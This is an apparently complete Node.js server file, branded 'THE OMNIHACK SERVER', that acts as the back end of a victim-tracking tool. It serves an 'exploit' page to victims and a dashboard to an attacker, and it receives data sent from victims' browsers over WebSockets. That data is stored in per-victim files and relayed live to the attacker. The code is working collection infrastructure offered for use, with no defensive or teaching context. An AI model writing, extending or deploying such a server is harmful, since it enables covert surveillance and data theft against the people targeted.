const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  cors: { origin: '*', methods: ['GET', 'POST'] }
});

app.use(express.json());
app.use(express.static('public'));

// Data store
if (!fs.existsSync('data')) fs.mkdirSync('data');

// Health check for ping
app.get('/ping', (req, res) => {
  res.json({ ok: true, time: new Date().toISOString() });
});

// Serve exploit page
app.get('/exploit/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'exploit.html'));
});

// Serve dashboard
app.get('/dashboard/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Serve main page
app.get('/', (req, res) => {
  res.redirect('/dashboard/ATTACKER');
});

// WebSocket — real-time communication
io.on('connection', (socket) => {
  console.log('[WS] Connected:', socket.id);

  // Victim connects
  socket.on('victim:join', (victimId) => {
    socket.join(`victim_${victimId}`);
    console.log(`[VICTIM] ${victimId} joined`);
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: true });
  });

  // Victim disconnects
  socket.on('victim:leave', (victimId) => {
    console.log(`[VICTIM] ${victimId} left`);
    io.to(`attacker_${victimId}`).emit('victim:status', { connected: false });
  });

  socket.on('disconnect', () => {
    console.log('[WS] Disconnected:', socket.id);
  });

  // Attacker connects
  socket.on('attacker:join', (victimId) => {
    socket.join(`attacker_${victimId}`);
    console.log(`[ATTACKER] watching victim ${victimId}`);
  });

  // Real-time data from victim
  socket.on('victim:data', ({ victimId, type, payload }) => {
    console.log(`[DATA] ${victimId} - ${type}`);

    // Save to file
    const filename = `data/${victimId}_${type}.json`;
    let existing = [];
    if (fs.existsSync(filename)) {
      existing = JSON.parse(fs.readFileSync(filename, 'utf8'));
    }
    existing.push({ ...payload, receivedAt: new Date().toISOString() });
    fs.writeFileSync(filename, JSON.stringify(existing, null, 2));

    // Forward to attacker in real-time
    io.to(`attacker_${victimId}`).emit('victim:data', { victimId, type, payload });
  });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`\n⚡ THE OMNIHACK SERVER RUNNING on port ${PORT}`);
  console.log(`   Exploit:   /exploit/VICTIM_ID`);
  console.log(`   Dashboard: /dashboard/VICTIM_ID\n`);
});